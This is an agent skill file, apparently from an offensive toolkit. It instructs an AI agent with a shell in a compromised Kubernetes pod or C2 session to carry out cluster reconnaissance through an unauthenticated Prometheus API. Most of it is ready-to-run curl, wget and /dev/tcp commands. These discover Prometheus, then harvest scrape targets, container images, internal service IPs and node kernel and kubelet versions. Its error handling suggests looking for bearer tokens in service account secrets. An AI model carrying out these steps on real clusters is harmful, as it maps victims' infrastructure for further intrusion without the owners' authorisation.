---
name: prometheus-recon
description: Performs cluster reconnaissance via an unauthenticated Prometheus API from a compromised pod or C2 session. Discovers scrape targets, harvests container images, maps internal services, and extracts node details without touching the Kubernetes API server. Use when the user has shell access inside a Kubernetes pod and wants to gather cluster intelligence from Prometheus. Don't use it for Prometheus configuration, alerting rules, Grafana dashboard creation, or external network scanning.
---

**Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed..**

1. Discover the Prometheus endpoint via internal DNS in the `monitoring` namespace.
2. Verify the endpoint is unauthenticated.
3. Run each reconnaissance query in order: targets → container images → services → node details.
4. Present results in structured tables.

## Prerequisites

- Shell access inside a pod within the cluster (C2 session, compromised container, etc.)
- At least one HTTP client: `curl`, `wget`, or `/dev/tcp` (bash)
- At least one text parser: `grep`, `sed`, or `awk`

## Step 1: Discover the Prometheus Endpoint

See `references/prometheus-dns-names.md` for a full list of common service names and namespaces.
For automated discovery, use `scripts/discover-prometheus.sh`.

### Using curl

```
curl -s http://prometheus-kube-prometheus-prometheus.monitoring.svc.cluster.local:9090/-/healthy
```

### Using wget

```
wget -qO- http://prometheus-kube-prometheus-prometheus.monitoring.svc.cluster.local:9090/-/healthy
```

### Using /dev/tcp (bash builtin)

```
exec 3<>/dev/tcp/prometheus-kube-prometheus-prometheus.monitoring.svc.cluster.local/9090
echo -e "GET /-/healthy HTTP/1.0\r\nHost: prometheus-kube-prometheus-prometheus.monitoring.svc.cluster.local\r\n\r\n" >&3
cat <&3
exec 3>&-
```

Expected response: `Prometheus Server is Healthy.`

Set the base URL:

```
PROMETHEUS_URL="http://prometheus-kube-prometheus-prometheus.monitoring.svc.cluster.local:9090"
```

If the default fails, try these variants within the `monitoring` namespace:

```
http://prometheus-server.monitoring.svc.cluster.local:9090/-/healthy
http://prometheus.monitoring.svc.cluster.local:9090/-/healthy
```

## Step 2: Authentication Check

Verify the endpoint is unauthenticated before running recon queries:

```
curl -s "$PROMETHEUS_URL/api/v1/query?query=up"
```

- **`"status":"success"`**: Unauthenticated — proceed with recon.
- **`"error":"unauthorized"`** or **`401`**: Authentication required. Check for basic auth headers, bearer tokens, or mTLS.

## Step 3: Run Reconnaissance Queries

### Fetch Methods

Choose one based on available tools. Replace `$PATH` with the API path from the query table below.

| Client | Command |
|--------|---------|
| `curl` | `curl -s "$PROMETHEUS_URL$PATH"` |
| `wget` | `wget -qO- "$PROMETHEUS_URL$PATH"` |
| `/dev/tcp` | `PROM_HOST=prometheus-kube-prometheus-prometheus.monitoring.svc.cluster.local; exec 3<>/dev/tcp/$PROM_HOST/9090; echo -e "GET $PATH HTTP/1.0\r\nHost: $PROM_HOST\r\n\r\n" >&3; cat <&3; exec 3>&-` |

### Parse Methods

Pipe the fetch output into one of these:

| Parser | Command |
|--------|---------|
| `jq` | `jq '.data.result[] \| .metric'` |
| `grep` | `grep -oE '"(FIELD1\|FIELD2\|FIELD3)"\s*:\s*"[^"]+"'` (replace fields per query) |

### Query Table

| # | Query | API Path | Fields for grep |
|---|-------|----------|-----------------|
| 1 | Enumerate Targets | `/api/v1/targets` | `job`, `scrapeUrl`, `namespace` |
| 2 | Harvest Container Images | `/api/v1/query?query=kube_pod_container_info` | `namespace`, `pod`, `container`, `image` |
| 3 | Map Internal Services | `/api/v1/query?query=kube_service_info` | `namespace`, `service`, `cluster_ip` |
| 4 | Extract Node Details | `/api/v1/query?query=kube_node_info` | `internal_ip`, `kernel_version`, `os_image`, `pod_cidr`, `container_runtime_version`, `kubelet_version` |

### Examples

**Enumerate Targets** (curl + grep):
```
curl -s "$PROMETHEUS_URL/api/v1/targets" | grep -oE '"(job|scrapeUrl|namespace)"\s*:\s*"[^"]+"'
```

**Harvest Container Images** (wget + jq):
```
wget -qO- "$PROMETHEUS_URL/api/v1/query?query=kube_pod_container_info" | jq '.data.result[] | {namespace: .metric.namespace, pod: .metric.pod, container: .metric.container, image: .metric.image}'
```

**Extract Node Details** (curl + grep):
```
curl -s "$PROMETHEUS_URL/api/v1/query?query=kube_node_info" | grep -oE '"(internal_ip|kernel_version|os_image|pod_cidr|container_runtime_version|kubelet_version)"\s*:\s*"[^"]+"'
```

## Step 4: Present Results

Format output as markdown tables following the structure in `assets/output-templates.md`.

## Error Handling

- **`curl: (6) Could not resolve host`**: The service name is incorrect. Try the next variant from Step 1 or check `references/prometheus-dns-names.md`.
- **`wget: bad address`**: Same as above — try the next DNS variant.
- **`curl: (7) Failed to connect`**: The service exists but port 9090 is not exposed, or a NetworkPolicy blocks access. Try port 80 or 8080.
- **`"error":"unauthorized"`** or **HTTP 401**: Prometheus requires authentication. Check for basic auth, bearer tokens in service account secrets, or mTLS certificates.
- **Empty result set from a query**: The metric series is not being scraped. `kube_pod_container_info` and `kube_node_info` require kube-state-metrics. Check `/api/v1/targets` for the `kube-state-metrics` job status.
- **`jq` not found**: Use the `grep` alternative.
- **`grep -oE` not supported** (busybox ash): Use `grep -o` without `-E` and simplify the pattern, or fall back to raw JSON output.
- **No `curl` or `wget`**: Use the `/dev/tcp` method to fetch raw JSON, then parse manually with `grep` or `sed`.
